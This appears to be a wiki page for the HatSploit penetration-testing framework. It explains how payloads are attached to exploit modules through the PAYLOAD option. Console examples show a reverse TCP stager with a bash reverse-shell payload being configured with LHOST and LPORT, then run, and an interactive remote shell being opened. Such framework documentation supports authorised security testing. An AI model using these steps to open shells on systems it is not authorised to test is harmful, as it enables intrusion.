* payload - stage that should be sent to target after exploitation, payloads used with modules through `PAYLOAD` option.

For learning how to write HatSploit payload: [[Writing payloads]]

## Using payload

For using payload with module you should not use `use` command or something like this, just use `set PAYLOAD <payload>` if module has `PAYLOAD` options in it (view module options - `show options`).

```
(hsf)> use exploit/unix/stager/reverse_tcp
[*] Using default payload unix/generic/bash_reverse_tcp...
(hsf: exploit: Reverse TCP Stager)> show options
 
Module Options (exploit/unix/stager/reverse_tcp):
 
    Option     Value                            Required    Description                 
    ------     -----                            --------    -----------                 
    FOREVER    no                               no          Start listener forever.     
    PAYLOAD    unix/generic/bash_reverse_tcp    yes         Payload to use.             
    SRVHOST    0.0.0.0                          yes         Local host to listen on.    
    SRVPORT    8888                             yes         Local port to listen on.    
 
 
Payload Options (unix/generic/bash_reverse_tcp):
 
    Option    Value            Required    Description    
    ------    -----            --------    -----------    
    LHOST     192.168.2.110    yes         Local host.    
    LPORT     8888             yes         Local port.    
 
(hsf: exploit: Reverse TCP Stager)>
```

This how looks like module with `PAYLOAD` option.

Example of `unix/generic/bash_reverse_tcp` payload work.

```
(hsf: exploit: Reverse TCP Stager)> run -j
[*] Configuring unix/generic/bash_reverse_tcp payload...
[*] Generating payload...
[*] Running module as a background job...
[i] Module started as a background job 0.
[*] Listening on port 8888...        
[*] Connecting to 192.168.2.110...   
[*] Establishing connection...       
[*] Listening on port 8888...        
[*] Connecting to 192.168.2.110...   
[*] Establishing connection...       
[+] Session 0 opened!                
(hsf: exploit: Reverse TCP Stager)> sessions -i unix 0
[*] Interacting with session 0...
[+] Interactive connection spawned!
[i] Type commands below.

sh -i
sh: no job control in this shell
sh-3.2$ 
```

Learn about sessions - [[Sessions management]]